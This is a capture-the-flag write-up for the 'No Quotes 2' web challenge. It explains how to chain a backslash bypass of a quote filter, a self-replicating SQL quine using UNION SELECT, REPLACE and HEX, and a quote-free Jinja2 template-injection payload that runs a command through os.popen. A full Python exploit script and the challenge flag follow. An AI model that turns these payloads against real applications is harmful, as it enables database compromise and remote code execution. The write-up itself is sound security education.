# No Quotes 2 - Writeup

**Category:** Web
**Author:** SteakEnthusiast
**Flag:** `uoftctf{d1d_y0u_wR173_4_pr0P3r_qU1n3_0r_u53_INFORMATION_SCHEMA???}`

## The Challenge

We're given a simple Flask login page. The goal? Get the flag from `/readflag`. Sounds easy, right? Well, there's a catch... actually, there are THREE catches.

## Looking at the Code

The app has a login form that does a SQL query like this:

```python
query = (
    "SELECT username, password FROM users "
    f"WHERE username = ('{username}') AND password = ('{password}')"
)
```

Classic SQL injection! But wait...

### Catch #1: The WAF (Web Application Firewall)

```python
def waf(value: str) -> bool:
    blacklist = ["'", '"']
    return any(char in value for char in blacklist)
```

No quotes allowed. At all. The challenge name literally tells us this.

### Catch #2: The Double-Check

Even if we bypass the SQL injection, there's this nasty verification:

```python
if not username == row[0] or not password == row[1]:
    return render_template("login.html", error="Invalid credentials.")
```

So our input username has to EXACTLY match what comes back from the database, and same for password. This means we can't just do `' OR 1=1--` tricks - we need to control what values come back.

### Catch #3: Getting the Flag

After login, the home page does this:

```python
return render_template_string(open("templates/home.html").read() % session["user"])
```

That `render_template_string` with user-controlled input screams **Server-Side Template Injection (SSTI)**! If we can control what `session["user"]` is, we can execute Python code.

## The Attack Plan

1. Bypass the WAF using a backslash trick
2. Use a UNION injection to control what comes back from the database
3. Make the returned values match our input (this is the tricky "quine" part)
4. Inject SSTI payload as the username to run `/readflag`

## Step 1: Bypassing the Quote Filter

Here's a cool trick with MySQL - backslashes escape quotes. If we send:
- Username: `\`
- Password: `) OR 1=1--`

The query becomes:
```sql
WHERE username = ('\') AND password = (') OR 1=1-- ')
```

The `\` escapes the closing quote, so MySQL thinks the username string is `') AND password = (`. The rest of our password becomes actual SQL code!

## Step 2: The SQL Quine Problem

Here's where it gets wild. We need to use UNION to return our own values:

```sql
) UNION SELECT 0x5c, 0x<password_hex>--
```

This returns `\` as username (0x5c in hex) and our password as... well, our password.

But wait - the password we send needs to EQUAL the password that comes back. So we need:
```
password input = ") UNION SELECT 0x5c, 0x<hex of this exact password>-- "
```

See the problem? The password needs to contain its own hex encoding. This is called a **quine** - a program that outputs itself!

### The Quine Solution

We use MySQL's `REPLACE` and `HEX` functions to make the password self-referential:

```sql
) UNION SELECT 0x<username_hex>, REPLACE(0x<template>, 0x23, HEX(0x<template>))--
```

Where the template contains a `#` placeholder that gets replaced with its own hex encoding. It's like inception for SQL queries.

The template `S` looks like:
```
) UNION SELECT 0x<username_hex>, REPLACE(0x#, 0x23, HEX(0x#))--
```

And the final password is `S` with `#` replaced by `HEX(S)`. When MySQL evaluates it, `REPLACE(0xDATA, 0x23, HEX(0xDATA))` gives us back the exact password string. Mind = blown.

## Step 3: The SSTI Payload

Now we need the username to be an SSTI payload that runs `/readflag`. But remember - NO QUOTES!

Normal SSTI for RCE:
```jinja2
{{request.application.__globals__.__builtins__.__import__('os').popen('/readflag').read()}}
```

Those quotes are a problem. Solution? Build strings using `chr()`:
- `'os'` = `chr(111) + chr(115)`
- `'/readflag'` = `chr(47) + chr(114) + chr(101) + ...`

But `chr()` isn't directly available in Jinja2 templates - we need to access it through `__builtins__`:

```jinja2
{{request.application.__globals__.__builtins__.__import__(
  request.application.__globals__.__builtins__.chr(111)+
  request.application.__globals__.__builtins__.chr(115)
).popen(
  request.application.__globals__.__builtins__.chr(47)+
  request.application.__globals__.__builtins__.chr(114)+
  ... (rest of /readflag)
).read()}}
```

Yeah, it's ugly. But it works!

## The Final Exploit

```python
import requests

# SSTI payload - builds 'os' and '/readflag' using chr()
bi = "request.application.__globals__.__builtins__"
def build_string(s):
    return "+".join(f"{bi}.chr({ord(c)})" for c in s)

ssti = f"{{{{{bi}.__import__({build_string('os')}).popen({build_string('/readflag')}).read()}}}}"

# Username is SSTI + backslash
username = ssti + "\\"
username_hex = username.encode().hex().upper()

# Build the SQL quine
S = f") UNION SELECT 0x{username_hex}, REPLACE(0x#, 0x23, HEX(0x#))-- "
DATA = S.encode().hex().upper()
password = S.replace("#", DATA)

# Send it!
session = requests.Session()
response = session.post("https://target/login", data={
    "username": username,
    "password": password
})

# Get the flag from /home
home = session.get("https://target/home")
print(home.text)  # Flag is rendered in the page!
```

## What We Learned

1. **Backslash escaping** can bypass quote filters in SQL
2. **SQL quines** are a real thing and they're beautiful
3. **SSTI** can be exploited without quotes using `chr()`
4. Sometimes you need to chain multiple vulnerabilities together

The flag hints at an alternative solution using `INFORMATION_SCHEMA` - you could potentially query the database's metadata tables to get around the quine problem. But where's the fun in that?

## Flag

```
uoftctf{d1d_y0u_wR173_4_pr0P3r_qU1n3_0r_u53_INFORMATION_SCHEMA???}
```

GG!
